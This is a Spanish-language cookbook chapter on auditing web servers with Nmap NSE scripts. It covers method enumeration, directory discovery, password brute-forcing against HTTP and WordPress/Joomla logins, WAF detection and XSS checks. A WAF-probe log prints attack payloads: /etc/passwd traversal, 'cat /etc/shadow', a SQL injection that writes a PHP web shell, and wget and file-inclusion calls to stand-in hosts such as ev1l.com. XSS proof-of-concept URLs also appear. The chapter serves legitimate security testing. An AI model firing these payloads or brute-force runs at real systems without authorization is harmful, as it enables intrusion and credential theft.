# Capítulo 5: Escaneo de servidores web

[← Capítulo 4](04%20-%20Cap%C3%ADtulo%204%20-%20Tareas%20de%20reconocimiento.md) | [Índice general](00%20-%20%C3%8Dndice%20general.md) | [Capítulo 6 →](06%20-%20Cap%C3%ADtulo%206%20-%20Escaneo%20de%20bases%20de%20datos.md)

El **protocolo de transferencia de hipertexto** (**HTTP**, *HyperText Transfer Protocol*) es posiblemente uno de los protocolos más populares en uso hoy en día. Los servidores web han evolucionado desde servir páginas estáticas hasta gestionar aplicaciones web complejas con interacción de usuarios. Esta evolución de las tecnologías web abre la puerta a entradas de usuario no saneadas que podrían alterar la lógica de una aplicación para realizar acciones maliciosas no deseadas. Los frameworks modernos de desarrollo web permiten que casi cualquier persona con conocimientos básicos de programación cree aplicaciones web en minutos, pero esto también ha provocado un aumento en el número de aplicaciones vulnerables en internet. La cantidad de scripts HTTP disponibles para el **Nmap Scripting Engine** (**NSE**) ha crecido con los años, y Nmap se ha convertido en un escáner web indispensable para los auditores de seguridad (*penetration testers*). No solo sirve para detectar aplicaciones web vulnerables o configuraciones incorrectas, sino que también puede rastrear (*crawl*) aplicaciones web en busca de todo tipo de información relevante.

Este capítulo explica cómo utilizar Nmap para auditar servidores web, desde la automatización de comprobaciones de configuración hasta la evaluación de aplicaciones web vulnerables. Presentaré algunos de los scripts NSE que he desarrollado a lo largo de los años y que utilizo al realizar pruebas de penetración web en **Websec**. Este capítulo abarca la detección de sistemas de filtrado de paquetes, la auditoría de contraseñas por fuerza bruta, el descubrimiento de archivos y directorios, y la evaluación de vulnerabilidades.

La mayoría de los scripts mostrados en este capítulo utilizan las bibliotecas NSE `http` y `httpspider`. Estas bibliotecas son altamente configurables. Consulta el *Apéndice A*, *Opciones de configuración de HTTP, HTTP pipelining y rastreo web*, para conocer las opciones avanzadas disponibles.

Este capítulo cubre las siguientes recetas:

- Listado de métodos HTTP soportados
- Descubrimiento de archivos y carpetas interesantes en servidores web
- Fuerza bruta contra autenticación HTTP
- Fuerza bruta contra aplicaciones web
- Detección de firewalls de aplicaciones web (WAF)
- Detección de posibles vulnerabilidades XST
- Detección de vulnerabilidades XSS
- Detección de vulnerabilidades de inyección SQL
- Búsqueda de aplicaciones web con credenciales por defecto
- Detección de políticas cross-domain inseguras
- Detección de sistemas de control de código fuente expuestos
- Auditoría de la fortaleza de las suites de cifrado en servidores SSL

## Listado de métodos HTTP soportados

Los servidores web admiten distintos métodos HTTP según su configuración y software, y algunos de ellos pueden resultar peligrosos bajo ciertas condiciones. Los administradores de sistemas y los auditores de seguridad necesitan una forma rápida de enumerar los métodos disponibles. NSE cuenta con varios scripts que permiten listar estos métodos potencialmente riesgosos y comprobar si además son accesibles.

Esta receta muestra cómo usar Nmap para enumerar todos los métodos HTTP soportados por un servidor web.

### Cómo hacerlo...

Abre una terminal e introduce el siguiente comando:

```bash
$ nmap -p80,443 --script http-methods --script-args http- methods.test-all=true <target>
```

Los resultados incluirán los métodos soportados por cada servidor web detectado en los puertos `80` o `443`:

```text
Nmap scan report for localhost (127.0.0.1)
Host is up (0.000042s latency).
PORT STATE SERVICE
80/tcp open      http
| http-methods:
|     Supported Methods: GET HEAD POST OPTIONS CONNECT
|_   Potentially risky methods: CONNECT
Nmap done: 1 IP address (1 host up) scanned in 0.28 seconds
```

Los métodos potencialmente riesgosos aparecerán marcados como tales en los resultados.

### Cómo funciona...

Las opciones de Nmap `-sV --script http-methods --script-args` y `http-methods.test-all=true` indican a Nmap que ejecute el script `http-methods` si detecta un servidor web. *Bernd Stroessenreuther* aportó el script NSE `http-methods`. Utiliza una lista predefinida de métodos, algunos potencialmente riesgosos, para determinar qué métodos soporta un servidor web.

El método HTTP `OPTIONS` está implementado en los servidores web para informar a los clientes sobre los métodos que soporta. Recuerda que este método no tiene en cuenta reglas de firewall ni de configuración, por lo que el hecho de que `OPTIONS` liste un método HTTP no significa necesariamente que sea accesible. El script `http-methods` probará todos los métodos (`GET`, `HEAD`, `POST`, `OPTIONS`, `TRACE`, `DELETE`, `CONNECT` y `PUT`) si se establece el argumento `http-methods.test-all`.

### Hay más...

Para comprobar individualmente el código de estado de respuesta de cada método, utiliza el argumento `http-methods.retest`:

```bash
$nmap -sV --script http-methods --script-args http-methods.retest
<target>
```

Considera el siguiente ejemplo de un servidor web con el método HTTP `CONNECT` habilitado de forma sospechosa:

```bash
$ nmap -sV --script http-methods --script-args http-methods.retest localhost
Nmap scan report for localhost (127.0.0.1) Host is up (0.000040s latency).
PORT STATE SERVICE
33070/tcpopen    unknown
| http-methods:
|     Supported Methods: GET HEAD POST OPTIONS CONNECT
|     Potentially risky methods: CONNECT
|     Status Lines:
|     GET: HTTP/1.1 200 OK
|     OPTIONS: HTTP/1.1 200 OK
|     HEAD: HTTP/1.1 200 OK
|     POST: HTTP/1.1 200 OK
|_   CONNECT: HTTP/1.1 400 Bad Request
Nmap done: 1 IP address (1 host up) scanned in 0.28 seconds
```

Por defecto, el script `http-methods` utiliza la carpeta raíz como ruta base (`/`). Si deseas establecer una ruta base diferente, configura el argumento `http-methods.url-path`:

```bash
# nmap -sV --script http-methods --script-args http-methods.url- path=/mypath/ <target>
```

Escaneemos un servidor web que se ejecuta en el puerto `80` usando la ruta `/webdav/`:

```bash
# nmap -sV --script http-methods --script-args http-methods.url- path=/mypath/ localhost
Nmap scan report for localhost (127.0.0.1)
Host is up (0.000037s latency).
PORT STATE SERVICE
80/tcp open      http
| http-methods:
|     Supported Methods: GET HEAD POST OPTIONS CONNECT
|     Potentially risky methods: CONNECT
|     Path tested: /webdav/
|     Status Lines:
|     CONNECT: HTTP/1.1 400 Bad Request
|     HEAD: HTTP/1.1 404 Not Found
|     GET: HTTP/1.1 404 Not Found
|     POST: HTTP/1.1 404 Not Found
|_   OPTIONS: HTTP/1.1 200 OK
Nmap done: 1 IP address (1 host up) scanned in 0.27 seconds
```

Esto hará que el script utilice la ruta especificada para llegar a distintas aplicaciones web alojadas en diferentes carpetas. En este caso, hemos encontrado habilitado en el servidor web el método potencialmente riesgoso `CONNECT`.

#### Métodos HTTP interesantes

Los métodos HTTP `TRACE`, `CONNECT`, `PUT` y `DELETE` pueden representar un riesgo de seguridad y deben probarse si un servidor o aplicación web los soporta.

`TRACE` hace que las aplicaciones sean susceptibles a ataques de **Cross-Site Tracing** (**XST**) y podría permitir que un atacante acceda a cookies marcadas como `httpOnly`. El método `CONNECT` puede permitir que el servidor web se utilice como un proxy web no autorizado. Los métodos `PUT` y `DELETE` pueden modificar el contenido de una carpeta, lo que podría aprovecharse si los permisos no están configurados correctamente.

Puedes obtener más información sobre los riesgos comunes asociados a cada método en <https://www.owasp.org/index.php/Testing_for_HTTP_Methods_and_XST_(OWASP-CM-008)>.

## Descubrimiento de archivos y carpetas interesantes en servidores web

Durante las auditorías de seguridad, una de las tareas cotidianas que no puede realizarse de forma manual es el descubrimiento de archivos y directorios alojados en servidores web. Existen varias herramientas diseñadas para esta tarea, pero Nmap destaca por su sólida base de datos de archivos de interés. En dicha base de datos encontrarás archivos README, volcados de bases de datos y copias de seguridad de configuración olvidadas; directorios comunes como paneles de administración o cargadores de archivos sin protección; e incluso cargas útiles de prueba para detectar recorridos de directorios (*directory traversal*) en aplicaciones web vulnerables. El script NSE `http-enum` también admite coincidencia avanzada de patrones y puede identificar versiones específicas de aplicaciones web.

Esta receta muestra cómo utilizar Nmap para escanear servidores web con el fin de descubrir archivos interesantes, directorios e incluso aplicaciones web vulnerables.

### Cómo hacerlo...

Abre tu terminal e introduce el siguiente comando:

```bash
$ nmap --script http-enum -sV <target>
```

Los resultados incluirán todos los archivos interesantes, directorios y aplicaciones encontrados:

```text
PORT STATE SERVICE
80/tcp open     http
| http-enum:
|    /blog/: Blog
|    /test.php: Test page
|    /robots.txt: Robots file
|    /css/cake.generic.css: CakePHP application
|    /img/cake.icon.png: CakePHP application
|_    /server-status/: Potentially interesting folder
```

### Cómo funciona...

Las opciones de Nmap `-sV --script http-enum` indican a Nmap que inicie el script `http-enum` si detecta un servidor web. *Ron Bowes* aportó originalmente el script `http-enum`, cuyo propósito principal era el descubrimiento de directorios. Desde entonces, la comunidad ha ido añadiendo nuevas huellas (*fingerprints*) para incluir otros archivos, como archivos de versión, README y copias de seguridad de bases de datos olvidadas. Su actualización más reciente incorpora la capacidad de cargar una base de datos de **Nikto**. Nunca se sabe qué ha quedado olvidado en un servidor web.

### Hay más...

Las huellas se almacenan en el archivo `http-fingerprints.lua` en `/nselib/data/` y están estructuradas como tablas de **Lua**. Una entrada tiene el siguiente aspecto:

```text
table.insert(fingerprints,
 category='cms',
 probes={
  {path='/changelog.txt'},
  {path='/tinymce/changelog.txt'},
 },
 matches={
 {match='Version (.-) ', output='Version \\1'},
 {output='Interesting, a changelog.'}
 }
})
```

Puedes añadir tus propias entradas a este archivo o utilizar uno diferente mediante el argumento `http-enum.fingerprintfile`:

```bash
$ nmap --script http-enum --script-args http- enum.fingerprintfile=./myfingerprints.txt -sV <target>
```

Por defecto, `http-enum` utiliza el directorio raíz como ruta base. Para establecer una ruta base distinta, usa el argumento `http-enum.basepath`:

```bash
$ nmap --script http-enum --script-args http-enum.basepath=/web/ -sV <target>
```

Para mostrar todas las entradas que devolvieron un código de estado que podría indicar que una página existe, utiliza el argumento `http-enum.displayall`:

```bash
$ nmap --script http-enum --script-args http-enum.displayall -sV <target>
```

#### Uso de una base de datos de Nikto

*Chris Sullo*, coautor de Nikto, sugirió una característica interesante que se implementó en el arsenal de NSE. El script `http-enum` ahora soporta el análisis de archivos de base de datos de Nikto. El script transforma dinámicamente las entradas en tablas de Lua y las añade a la base de datos de huellas existente si aún no figuran en ella. Utiliza el argumento `http-enum.nikto-db-path` para usar una base de datos de Nikto:

```bash
$ nmap --script http-enum --script-args http-enum.nikto-db-path=<Path to Nikto DB file> -sV <target>
```

## Ataque de fuerza bruta contra la autenticación HTTP

Hoy en día, muchos *routers* domésticos, cámaras web IP y aplicaciones web siguen dependiendo de la autenticación HTTP. Como administradores de sistemas o *pentesters*, debemos asegurarnos de que las cuentas del sistema o de usuario no utilicen credenciales débiles. El script NSE `http-brute` puede ejecutar ataques de diccionario robustos contra la autenticación HTTP *basic*, *digest* y NTLM.

Esta receta muestra cómo realizar auditorías de contraseñas por fuerza bruta contra servidores web que utilizan autenticación HTTP.

### Cómo hacerlo...

Usa el siguiente comando de Nmap para realizar una auditoría de contraseñas por fuerza bruta contra un recurso protegido por autenticación HTTP *basic*:

```bash
$ nmap -p80 --script http-brute <target>
```

Los resultados devolverán todas las cuentas válidas (si existe alguna):

```text
PORT STATE SERVICE REASON
80/tcp open      http syn-ack
| http-brute:
|    Accounts
|    admin:secret => Valid credentials
|    Statistics
|_    Perfomed 603 guesses in 7 seconds, average tps: 86
```

### Cómo funciona...

Las opciones `-sV --script http-brute` de Nmap le indican que lance el script `http-brute` contra cualquier servidor web encontrado. *Patrik Karlsson* realizó el *commit* inicial de este script, creado para lanzar ataques de diccionario contra URIs protegidas mediante autenticación HTTP.

De forma predeterminada, el script `http-brute` utiliza los archivos de base de datos `usernames.lst` y `passwords.lst` ubicados en `/nselib/data/` para probar cada contraseña, para cada usuario, con el objetivo de encontrar una cuenta válida.

### Hay más...

El script `http-brute` depende de las bibliotecas NSE `unpwdb` y `brute`. Consulta el *Apéndice B*, *Opciones de auditoría de contraseñas por fuerza bruta*, para obtener más información.

Para usar una lista distinta de nombres de usuario y contraseñas, define los argumentos `userdb` y `passdb`:

```bash
$ nmap -sV --script http-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt <target>
```

Para finalizar después de encontrar una cuenta válida, usa el argumento `brute.firstOnly`:

```bash
$ nmap -sV --script http-brute --script-args brute.firstOnly <target>
```

De forma predeterminada, `http-brute` utiliza la plantilla de temporización (*timing template*) de Nmap para establecer los siguientes límites de tiempo (*timeout*):

- **-T3, T2, T1**: 10 minutos
- **-T4**: 5 minutos
- **-T5**: 3 minutos

Para establecer un límite de tiempo distinto, usa el argumento `unpwd.timelimit`. Para ejecutarlo de forma indefinida, establécelo en `0`:

```bash
$ nmap -sV --script http-brute --script-argsunpwdb.timelimit=0 <target>
$ nmap -sV --script http-brute --script-args unpwdb.timelimit=60m <target>
```

#### Modos de fuerza bruta

La biblioteca `brute` admite distintos modos que alteran las combinaciones empleadas en el ataque. Los modos disponibles son los siguientes:

- `user`: en este modo, para cada usuario listado en `userdb`, se probarán todas las contraseñas de `passdb`:

  ```bash
  $ nmap --script http-brute --script-args brute.mode=user <target>
  ```
- `pass`: en este modo, para cada contraseña listada en `passdb`, se probarán todos los usuarios de `userdb`:

  ```bash
  $ nmap --script http-brute --script-args brute.mode=pass <target>
  ```
- `creds`: este modo requiere el argumento adicional `brute.credfile`:

  ```bash
  $ nmap --script http-brute --script-args brute.mode=creds,brute.credfile=./creds.txt <target>
  ```

## Ataque de fuerza bruta contra aplicaciones web

Realizar auditorías de contraseñas por fuerza bruta contra aplicaciones web es un paso esencial para evaluar la robustez de las contraseñas de las cuentas del sistema. Nmap ofrece una excelente flexibilidad, ya que es totalmente configurable y contiene una base de datos de aplicaciones web populares, como **WordPress**, **Joomla!**, **Django**, **Drupal**, **MediaWiki** y **WebSphere**.

Esta receta muestra cómo realizar auditorías de contraseñas por fuerza bruta contra aplicaciones web populares y personalizadas con Nmap.

### Cómo hacerlo...

Usa el siguiente comando de Nmap para realizar una auditoría de contraseñas por fuerza bruta contra aplicaciones web que utilizan formularios:

```bash
$ nmap --script http-form-brute -sV <target>
```

Cualquier credencial encontrada se mostrará en el resultado del escaneo:

```text
PORT STATE SERVICE REASON
80/tcp open     http syn-ack
| http-form-brute:
|     Accounts
|     user:secret - Valid credentials
|     Statistics
|_    Perfomed 60023 guesses in 467 seconds, average tps: 138
```

### Cómo funciona...

Las opciones `-sV --script` y `http-form-brute` de Nmap le indican que lance el script `http-form-brute` contra cualquier servidor web. *Patrik Karlsson* realizó el *commit* inicial de este script, creado para lanzar ataques de diccionario contra sistemas de autenticación basados en formularios web. El script intenta detectar automáticamente los campos del formulario necesarios para autenticarse en la aplicación web y utiliza internamente una base de datos de aplicaciones populares para ayudar durante la fase de detección del formulario.

### Hay más...

El script `http-form-brute` depende de la detección correcta de los campos del formulario. A menudo será necesario establecer manualmente el nombre de los campos que almacenan las variables de usuario y contraseña mediante argumentos del script. Si se establece el argumento de script `http-form-brute.passvar`, no se realizará la detección del formulario:

```bash
$ nmap -sV --script http-form-brute --script-args http-form- brute.passvar=contrasenia,http-form-brute.uservar=usuario <target>
```

De manera similar, a menudo necesitarás configurar los argumentos de script `http-form-brute.onsuccess` o `http-form-brute.onfailure` para definir los mensajes de éxito o error devueltos al intentar autenticarse en aplicaciones web:

```bash
$nmap -sV --script http-form-brute --script-args http-form- brute.onsuccess=Exito <target>
```

#### Ataque de fuerza bruta contra instalaciones de WordPress

Si estás apuntando a una aplicación popular, recuerda comprobar si existen scripts NSE especializados para atacarla. Por ejemplo, las instalaciones de **WordPress** se pueden auditar con el script `http-wordpress-brute`:

```bash
$ nmap -sV --script http-wordpress-brute <target>
```

Para establecer el número de hilos (*threads*), usa el argumento de script `http-wordpress-brute.threads`:

```bash
$ nmap -sV --script http-wordpress-brute --script-args http-wordpress-brute.threads=5 <target>
```

Si el servidor utiliza *virtual hosting*, configura el campo de host mediante el argumento `http-wordpress-brute.hostname`:

```bash
$ nmap -sV --script http-wordpress-brute --script-args http-wordpress-brute.hostname="jolly.coffee" <target>
```

Para establecer una URI de inicio de sesión distinta, usa el argumento `http-wordpress-brute.uri`:

```bash
$ nmap -sV --script http-wordpress-brute --script-args http-wordpress- brute.uri="/hidden-wp-login.php" <target>
```

Para cambiar el nombre de la variable `POST` que almacena los nombres de usuario y las contraseñas, configura los argumentos `http-wordpress-brute.uservar` y `http-wordpress-brute.passvar`:

```bash
$ nmap -sV --script http-wordpress-brute --script-args http-wordpress-brute.uservar=usuario,http-wordpress-brute.passvar=pasguord <target>
```

#### Ataque de fuerza bruta contra instalaciones de Joomla

Otro buen ejemplo de script NSE especializado en fuerza bruta es `http-joomla-brute`. Este script está diseñado para realizar auditorías de contraseñas por fuerza bruta contra instalaciones de Joomla. De forma predeterminada, nuestro script genérico de fuerza bruta para HTTP fallará contra **Joomla CMS**, ya que la aplicación genera dinámicamente un token de seguridad. Sin embargo, este script NSE lo obtendrá automáticamente y lo incluirá en las peticiones de inicio de sesión. Usa el siguiente comando de Nmap para lanzar el script:

```bash
$ nmap -sV --script http-joomla-brute <target>
```

Para establecer el número de hilos, usa el argumento de script `http-joomla-brute.threads`:

```bash
$ nmap -p80 --script http-joomla-brute --script-args http-joomla- brute.threads=5 <target>
```

Para cambiar el nombre de la variable `POST` que almacena la información de inicio de sesión, configura los argumentos `http-joomla-brute.uservar` y `http-joomla-brute.passvar`:

```bash
$ nmap -sV --script http-joomla-brute --script-args http-joomla- brute.uservar=usuario,http-joomla-brute.passvar=pasguord <target>
```

## Detección de firewalls de aplicaciones web

Los servidores web suelen estar protegidos por sistemas de filtrado de paquetes que descartan o redirigen los paquetes sospechosos de ser maliciosos. Los *pentesters* web se benefician de saber que existe un sistema de filtrado de tráfico entre ellos y la aplicación objetivo. Si ese es el caso, pueden probar técnicas más raras o sigilosas para evadir el **Web Application Firewall** (**WAF**) o el **Intrusion Prevention System** (**IPS**).

Esta receta demuestra cómo usar Nmap para detectar sistemas de filtrado de paquetes, como un WAF o un IPS delante de una aplicación web.

### Cómo hacerlo...

Los pasos para usar Nmap en la detección de WAFs son los siguientes:

1. Introduce el siguiente comando de Nmap:

   ```bash
   $ nmap -sV --script http-waf-detect,http-waf-fingerprint <target>
   ```
2. El script `http-waf-detect` te indicará si se detectó un sistema de filtrado de paquetes:

   ```text
   PORT STATE SERVICE
   80/tcp open      http
   |_http-waf-detect: IDS/IPS/WAF detected
   ```
3. El script `http-waf-fingerprint` devolverá el nombre del producto si logra identificarlo:

   ```text
   PORT STATE SERVICE REASON
   80/tcp open      http syn-ackttl 58
   | http-waf-fingerprint:
   |    Detected WAF
   |_   Cloudflare
   ```

Los resultados variarán de un producto a otro, pero la detección del sistema de filtrado de tráfico es posible porque podemos observar respuestas diferentes en la aplicación web cuando se utiliza un *payload* malicioso.

### Cómo funciona...

Las opciones `-sV --script http-waf-detect` y `http-waf-fingerprint` de Nmap inician los scripts NSE `http-waf-detect` y `http-waf-fingerprint` en cualquier servidor web encontrado. Yo desarrollé `http-waf-detect` para determinar si había WAFs o IPS filtrando peticiones HTTP con *payloads* maliciosos. El script `http-waf-fingerprint`, desarrollado por *Hani Benhabiles*, intenta identificar el producto WAF mediante sondas (*probes*).

El script `http-waf-detect` funciona guardando el código de estado —y opcionalmente el cuerpo de la página— de una petición `HTTP GET` segura y comparándolo con peticiones que contienen *payloads* de ataque para las vulnerabilidades más comunes de aplicaciones web. Dado que cada *payload* malicioso se almacena en un parámetro HTTP con un nombre aleatorio, es poco probable que la aplicación web lo utilice como nombre de parámetro. Solo los sistemas de filtrado de paquetes reaccionarían y alterarían alguno de los códigos de estado devueltos para responder con un código de estado HTTP `403` (Forbidden) o modificar el contenido de la página.

El script `http-waf-detect` utiliza una base de datos de huellas (*fingerprint database*) para reconocer cabeceras y *cookies* especiales en las respuestas con el fin de intentar identificar productos como **ImpervaIncapsula**, **Cloudflare**, **USP-SES**, **Cisco ACE XML Gateway** y **ModSecurity**.

### Hay más...

Para detectar cambios en el cuerpo de la respuesta, usa el argumento `http-waf-detect.detectBodyChanges`. Te recomiendo habilitarlo cuando trabajes con páginas con poco contenido dinámico:

```bash
$ nmap -sV --script http-waf-detect --script-args="http-waf- detect.detectBodyChanges" <target>
```

Para incluir *payloads* de ataque más ruidosos, usa el argumento de script `http-waf-detect.aggro`. Este modo genera más peticiones HTTP, pero también puede provocar una respuesta en más productos:

```text
Initiating NSE at 23:03
NSE: http-waf-detect: Requesting URI /abc.php
NSE: Final http cache size (1160 bytes) of max size of 1000000 NSE: Probing with payload:? p4yl04d=../../../../../../../../../../.
./../../../../../../etc/passwd NSE: Probing with payload:?
p4yl04d2=1%20UNION%20ALL%20SELECT%201,2,3,table_name
%20FROM%20informat    ion_schema.tables
NSE: Probing with payload:?p4yl04d3=<script>alert(document.cookie)
</script>
NSE: Probing with payload:?p4yl04d=cat%20/etc/shadow NSE: Probing with payload:?p4yl04d=id;uname%20-a
NSE: Probing with payload:?p4yl04d=<?php%20phpinfo();%20?> NSE: Probing with payload:?p4yl04d='%20OR%20'A'='A
NSE: Probing with payload:?p4yl04d=http://google.com
NSE: Probing with payload:?p4yl04d=http://evilsite.com/evilfile.php NSE: Probing with payload:?p4yl04d=cat%20/etc/passwd
NSE: Probing with payload:?p4yl04d=ping%20google.com
NSE: Probing with payload:?p4yl04d=hostname%00 NSE: Probing with payload:?p4yl04d=
<img%20src='x'%20onerror=alert(document.cookie)%20/>
NSE: Probing with payload:?p4yl04d=wget%20http://ev1l.com/xpl01t.txt NSE: Probing with payload:?p4yl04d=UNION%20SELECT%20'<?
%20system($_GET['command']);%20?
>',2,3%20INTO%20OUTFILE%20'/var/www/w3bsh3ll.php'--
```

De manera similar, el script `http-waf-fingerprint` dispone del argumento de script `http-waf-fingerprint.intensive` para aumentar el número de sondas utilizadas:

```bash
$ nmap -p80 --script http-waf-fingerprint --script-args http-waf- fingerprint.intensive=1 <target>
```

Para establecer una URI distinta para las sondas, configura los argumentos `http-waf-fingerprint.root` y `http-waf-detect.uri`:

```bash
$ nmap -p80 --script http-waf-detect --script-args http-waf- detect.uri=/webapp/,http-waf-fingerprint.root=/webapp/ <target>
```

## Detección de posibles vulnerabilidades XST

Las vulnerabilidades de **Cross-Site Scripting** (**XSS**) provocan vulnerabilidades XST en servidores web donde el método HTTP `TRACE` está habilitado. Esta técnica se utiliza principalmente para eludir las restricciones de *cookies* impuestas por la directiva `httpOnly`. Los *pentesters* pueden ahorrar tiempo usando Nmap para determinar rápidamente si el servidor web tiene habilitado el método `TRACE`.

Esta receta describe cómo usar Nmap para comprobar si el método HTTP `TRACE` está habilitado y es susceptible a posibles vulnerabilidades XST.

### Cómo hacerlo...

Para detectar vulnerabilidades XST explotables con Nmap, sigue estos pasos:

1. Abre una terminal e introduce el siguiente comando de Nmap:

   ```bash
   $ nmap -sV --script http-methods,http-trace --script-args http-methods.retest <target>
   ```
2. Si `TRACE` está habilitado y accesible, deberíamos ver algo similar a esto:

   ```text
   PORT STATE SERVICE
   80/tcp     open http
   |_http-trace: TRACE is enabled
   | http-methods: GET HEAD POST OPTIONS TRACE
   | Potentially risky methods: TRACE
   | See http://nmap.org/nsedoc/scripts/http-methods.html
   | GET / -> HTTP/1.1 200 OK
   |
   | HEAD / -> HTTP/1.1 200 OK
   |
   | POST / -> HTTP/1.1 200 OK
   |
   | OPTIONS / -> HTTP/1.1 200 OK
   |
   |_TRACE / -> HTTP/1.1 200 OK
   ```
3. De lo contrario, `http-trace` no devolverá nada y `TRACE` no aparecerá listado bajo `http-methods`:

   ```text
   PORT STATE SERVICE
   80/tcp open     http
   | http-methods: GET HEAD POST OPTIONS
   | GET / -> HTTP/1.1 200 OK
   |
   | HEAD / -> HTTP/1.1 200 OK
   |
   | POST / -> HTTP/1.1 200 OK
   |
   |_OPTIONS / -> HTTP/1.1 200 OK
   Nmap done: 1 IP address (1 host up) scanned in 14.41 seconds
   ```

### Cómo funciona...

Las opciones `-sV --script http-methods`, `http-trace --script-args` y `http-methods.retest` de Nmap le indican que lance los scripts NSE `http-methods` y `http-trace` si se detecta un servidor web y que pruebe individualmente cada uno de los métodos devueltos por la petición `HTTP OPTIONS`.

*Bernd Stroessenreuther* envió `http-methods`, que envía una petición `OPTIONS` para enumerar los métodos admitidos por un servidor web. El argumento de script `retest` prueba de forma individual cada uno de los métodos disponibles y devuelve el código de respuesta.

Yo escribí el script `http-trace` y su propósito es detectar la disponibilidad del método HTTP `TRACE`. Simplemente envía una petición `TRACE` y busca un código de estado `200`, o comprueba si el servidor devuelve la misma petición reflejada (*echoed back*). Las distintas cabeceras resultantes de esta petición especial se devuelven porque pueden filtrar información sensible.

### Hay más...

Al establecer el argumento de script `http-methods.retest`, podemos probar cada método `HTTP` listado por `OPTIONS` y analizar el valor de retorno para concluir si `TRACE` es accesible y no está bloqueado por un *firewall* o reglas de configuración:

```bash
$ nmap -sV --script http-methods,http-trace --script-args http- methods.retest <target>
PORT STATE SERVICE
80/tcp     open http
|_http-trace: TRACE is enabled
| http-methods: GET HEAD POST OPTIONS TRACE
| Potentially risky methods: TRACE
| See http://nmap.org/nsedoc/scripts/http-methods.html
| GET / -> HTTP/1.1 200 OK
|
| HEAD / -> HTTP/1.1 200 OK
|
| POST / -> HTTP/1.1 200 OK
|
| OPTIONS / -> HTTP/1.1 200 OK
|
|_TRACE / -> HTTP/1.1 200 OK
```

Recuerda que el método `TRACE` podría estar habilitado y no listado por `OPTIONS`, por lo que es fundamental ejecutar el script `http-methods` con opciones de script como `http-methods.retest` o `http-methods.test-all`.

Usa los argumentos `http-trace.path` y `http-methods.url-path` para solicitar una ruta distinta a la carpeta raíz (`/`):

```bash
$ nmap -sV --script http-methods,http-trace --script-args http- methods.retest,http-trace.path=/secret/,http-methods.url-path=/secret/ <target>
```

El script funcionará tal como se describió anteriormente, pero usará la URI especificada para acceder a la aplicación web.

## Detección de vulnerabilidades XSS

Las vulnerabilidades XSS permiten a los atacantes suplantar contenido, robar *cookies* de usuario e incluso ejecutar código malicioso en los navegadores de los usuarios. Los *pentesters* web pueden usar Nmap para descubrir estas vulnerabilidades en servidores web de manera automatizada. Aunque hay margen de mejora en este módulo, es un buen punto de partida para las pruebas de XSS.

Esta receta muestra cómo encontrar vulnerabilidades XSS en aplicaciones web con Nmap NSE.

### Cómo hacerlo...

Para detectar vulnerabilidades XSS en aplicaciones web con Nmap, sigue estos pasos:

1. Abre una terminal y usa el siguiente comando de Nmap:

   ```bash
   $ nmap -sV --script http-unsafe-output-escaping <target>
   ```
2. Las posibles vulnerabilidades XSS se listarán en los resultados:

   ```text
   PORT STATE SERVICE REASON
   80/tcp open      http syn-ack
   | http-unsafe-output-escaping:
   |_   Characters [> " '] reflected in parameter id at http://target/1.php?id=1
   ```

   La salida del script también incluirá los parámetros `GET` vulnerables y qué caracteres fueron devueltos sin ser filtrados ni codificados.
3. Si estás trabajando con un servidor PHP, ejecuta el siguiente comando de Nmap:

   ```bash
   $nmap -sV --script http-phpself-xss,http-unsafe-output-escaping <target>
   ```

   Frente a un servidor web con archivos vulnerables, verás una salida similar a la siguiente:

   ```text
   PORT STATE SERVICE REASON
   80/tcp open     http syn-ack
   | http-phpself-xss:
   |    VULNERABLE:
   |    Unsafe use of $_SERVER["PHP_SELF"] in PHP files
   |    State: VULNERABLE (Exploitable)
   |    Description:
   |    PHP files are not handling safely the variable
   $_SERVER["PHP_SELF"] causing Reflected Cross Site Scripting vulnerabilities.
   |
   |     Extra information:
   |
   |     Vulnerable files with proof of concept:
   | http://calderonpale.com/sillyapp/three.php/%27%22/%3E% 3Cscript%3Ealert(1)%3C/script%3E
   | http://calderonpale.com/sillyapp/secret/2.php/%27%22/%3E
   %3Cscript%3Ealert(1)%3C/script%3E
   | http://calderonpale.com/sillyapp/1.php/%27%22/%3E%3Cscript% 3Ealert(1)%3C/script%3E
   | http://calderonpale.com/sillyapp/secret/1.php/%27%22/%3E%3C script%3Ealert(1)%3C/script%3E
   |    Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=calderonpale.com
   |    References:
   |     http://php.net/manual/en/reserved.variables.server.php
   |_   https://www.owasp.org/index.php/Cross- site_Scripting_(XSS)
   | http-unsafe-output-escaping:
   |_    Characters [> " '] reflected in parameter hola at http://calderonpale.com/sillyapp/secret/1.php?hola=1
   ```

### Cómo funciona...

*Martin Holst Swende* escribió el script `http-unsafe-output-escaping`, que rastrea (*spiders*) un servidor web para detectar posibles problemas en la forma en que las aplicaciones web devuelven la salida basada en la entrada del usuario. El script inserta el siguiente *payload* en todos los parámetros y busca la cadena:

```text
ghz%3Ehzx%22zxc%27xcv
```

Este *payload* está diseñado para detectar los caracteres que podrían provocar vulnerabilidades XSS. Se requiere verificación manual para confirmar cualquier resultado notificado por este script.

Yo escribí el script `http-phpself-xss` para detectar las vulnerabilidades XSS causadas por la falta de sanitización de la variable `$_SERVER["PHP_SELF"]`. El script rastreará un servidor web para encontrar todos los archivos con extensión `.php` y anexará el siguiente *payload* a cada URI:

```text
/%27%22/%3E%3Cscript%3Ealert(1)%3C/script%3E
```

Si el mismo patrón se refleja en el sitio web, una página utiliza la variable `$_SERVER["PHP_SELF"]` de forma insegura.

> [!important] Nota importante
> La documentación oficial de los scripts `http-unsafe-output-escaping` y `http-phpself-xss` se encuentra en las siguientes URL:
>
> <https://nmap.org/nsedoc/scripts/http-phpself-xss.html>
>
> <https://nmap.org/nsedoc/scripts/http-unsafe-output-escaping.html>

### Hay más...

El script `http-xssed` consulta la base de datos en línea <http://xssed.com/>, el mayor archivo de sitios web vulnerables a XSS. Usa el siguiente comando para comprobar si el servidor web que estás escaneando ha sido reportado anteriormente:

```bash
$ nmap -sV --script http-xssed <target>
PORT STATE SERVICE REASON
80/tcp open     http syn-ack
| http-xssed:
|     xssed.com found the following previously reported XSS vulnerabilities marked as unfixed:
|
|     /redirect/links.aspx?page=http://xssed.com
|
|     /derefer.php?url=http://xssed.com/
|
|    xssed.com found the following previously reported XSS vulnerabilities marked as fixed:
|
|_   /myBook/myregion.php?targetUrl=javascript:alert(1);
```

## Búsqueda de vulnerabilidades de inyección SQL

